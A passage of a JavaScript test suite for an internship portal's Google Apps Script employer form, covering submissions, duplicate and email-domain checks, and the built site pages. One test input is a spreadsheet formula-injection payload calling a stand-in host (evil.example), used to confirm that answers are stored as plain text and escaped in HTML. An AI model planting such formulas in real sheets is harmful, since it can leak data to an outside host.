        for (const question of Object.keys(answers)) expect(form.items.map((i) => i.title)).toContain(question);
        appsScript.onEmployerSubmit({
            source: form,
            response: { getItemResponses: () => Object.entries(answers).map(([q, a]) => ({ getItem: () => ({ getTitle: () => q }), getResponse: () => a })) }
        });
    };

    test('setting it up makes one form, filed in the sheet, that asks for each column in the domains the portal has', () => {
        appsScript.setUpEmployerForm();
        expect(form.destination).toBe('sheet-1');
        expect(triggers).toEqual([{ fn: 'onEmployerSubmit', form }]);
        expect(logs).toEqual([`The employer form: ${FORM_URL}`]);
        expect(form.items.find((i) => i.title === 'Domain').choices).toEqual(SELECTABLE_DOMAIN_NAMES);
        expect(form.items.filter((i) => i.required).map((i) => i.title)).toEqual(expect.arrayContaining(['Company', 'Title', 'Domain', 'Description', 'Your work email', 'Company website']));
        // Every other question is named after the column its answer goes to.
        const aboutTheEmployer = ['Your work email', 'Company website', 'Company LinkedIn', 'About the company'];
        for (const { title } of form.items) if (!aboutTheEmployer.includes(title)) expect(HEADERS).toContain(title);
        expect(() => appsScript.setUpEmployerForm()).toThrow(`The employer form already exists: ${FORM_URL}`);
    });

    const formula = '=IMPORTXML("https://evil.example", "//a")\nWrite tests for robot firmware.';

    test('a submission arrives as a Pending review row, its new company as Upcoming, with the checks in a note', () => {
        submit({
            'Your work email': 'jo@acme-robotics.example', Company: 'Acme Robotics', 'Company website': 'https://www.acme-robotics.example/careers',
            Industry: 'Robotics', 'About the company': 'Acme Robotics builds warehouse robots.', Title: 'Robotics Intern',
            Domain: 'Software Engineering', Description: formula, Duration: '3/4 of a year', Deadline: '2026-12-31'
        });
        const sent = internships.sent[0];
        // Under the last row, over the unticked boxes, and every answer kept as text, never a formula or a date.
        expect(sent.slice(0, 5)).toEqual(["'Pending review", "'Acme Robotics", "'Robotics Intern", "'Software Engineering", `'${formula}`]);
        expect([sent[col('Duration')], sent[col('Industry')], sent[col('Featured')]]).toEqual(["'3/4 of a year", "'Robotics", '']);
        expect(sent[col('Trending')]).toBe(''); // only the sourcing agent, or an admin, says an internship is trending
        const deadline = sent[col('Deadline')];
        expect(isDate(deadline) && [deadline.getFullYear(), deadline.getMonth() + 1, deadline.getDate()]).toEqual([2026, 12, 31]);
        expect(internships.rows[2][0]).toBe('Pending review');
        expect(internships.rows[4][col('Featured')]).toBe(false);
        expect(internships.notes['3,1']).toBe([
            'From jo@acme-robotics.example, through the employer form.',
            "Their email is at their website's domain, acme-robotics.example.",
            'A new company, added to the Companies tab as Upcoming. Its page goes up with its first published internship, so check its row too.'
        ].join('\n'));
        expect(companies.rows[COMPANIES.length + 1]).toEqual(['Acme Robotics', 'Upcoming', 'Robotics', 'Acme Robotics builds warehouse robots.', 'https://www.acme-robotics.example/careers', '']);
    });

    test('the same internship sent again, from an email off the website\'s domain, says both', () => {
        submit({
            'Your work email': 'acme.robotics.hr@gmail.com', Company: 'acme robotics', 'Company website': 'https://acme-robotics.example',
            Industry: 'Robotics', 'About the company': 'Warehouse robots.', Title: 'Robotics intern', Domain: 'Software Engineering',
            Description: 'The same internship again.'
        });
        expect(internships.rows[3][0]).toBe('Pending review');
        expect(internships.notes['4,1']).toBe([
            'From acme.robotics.hr@gmail.com, through the employer form.',
            "Check before publishing: their email is at gmail.com, not at their website's domain, acme-robotics.example.",
            'acme robotics is already on the Companies tab: check the internship is really theirs.',
            'Row 3 has the same title and company: only one of the two can be published.'
        ].join('\n'));
        expect(companies.rows).toHaveLength(COMPANIES.length + 2);
    });

    test('once an admin publishes it, it is an internship at its new company, and For employers links to the form', () => {
        // The tabs as Google publishes them: dates as the column shows them, boxes as TRUE and FALSE.
        const cell = (v) => {
            const s = isDate(v) ? [v.getFullYear(), v.getMonth() + 1, v.getDate()].map((n) => String(n).padStart(2, '0')).join('-')
                : typeof v === 'boolean' ? String(v).toUpperCase() : String(v);
            return /[",\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
        };
        const csv = (t) => t.rows.map((r) => r.map(cell).join(',')).join('\n');
        internships.rows[2][col('Status')] = 'Published';
        const out = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-employer-'));
        try {
            const result = build(out, SITE, {
                sheet: { internships: records(csv(internships), 'Internships'), companies: records(csv(companies), 'Companies') },
                now: Date.parse('2026-12-16T12:00:00+05:30'),
                employerForm: FORM_URL
            });
            const built = htmlIn(out);
            expect(result.problems).toEqual([]);
            const html = built[`internships${path.sep}robotics-intern-acme-robotics.html`];
            expect(html).toContain('Write tests for robot firmware.');
            expect(html).toContain('=IMPORTXML(&quot;https://evil.example&quot;');
            expect(html).toContain('register.html?role=student&amp;domain=Software%20Engineering');
            expect(built[`companies${path.sep}acme-robotics.html`]).toContain('Acme Robotics builds warehouse robots.');
            expect(built['index.html']).toContain(`<a class="btn btn-line" href="${FORM_URL}">Submit an internship</a>`);
            expect(built['index.html']).toContain('<h3>How can a company list its internship here?</h3>\n  <p>Submit it with the form under For employers on this page.');
            // A company outside TEN is listed, but every internship is still applied for through TEN.
            expect(built['internships.html']).toContain('<title>Internships at TEN and other companies | TEN Internships</title>');
            expect(built['index.html']).toContain('Internships from TEN, The Entrepreneurship Network, and other companies. You apply for every one of them through TEN Virtual Internships.');
            expect(brokenLinks(out, built)).toEqual([]);
            expectPortalLinksTracked(built);
        } finally {
            fs.rmSync(out, { recursive: true, force: true });
        }
    });

    test('with no form, or one not on https, For employers gives the email address', () => {
        const out = fs.mkdtempSync(path.join(os.tmpdir(), 'aggregator-noform-'));
        try {
            const result = build(out, SITE, { employerForm: 'http://forms.example/apply' });
            const home = fs.readFileSync(path.join(out, 'index.html'), 'utf8');
            expect(result.problems).toEqual(['EMPLOYER_FORM_URL "http://forms.example/apply" does not start with https://, so For employers links to no form']);
            expect(home).not.toContain('Submit an internship');
            expect(home).toContain('To list yours, write to <a href="mailto:hr@entrepreneurshipnetwork.net">');
            expect(home).toContain('<h3>How can a company list its internship here?</h3>\n  <p>Write to hr@entrepreneurshipnetwork.net.');
        } finally {
            fs.rmSync(out, { recursive: true, force: true });
        }
    });
});
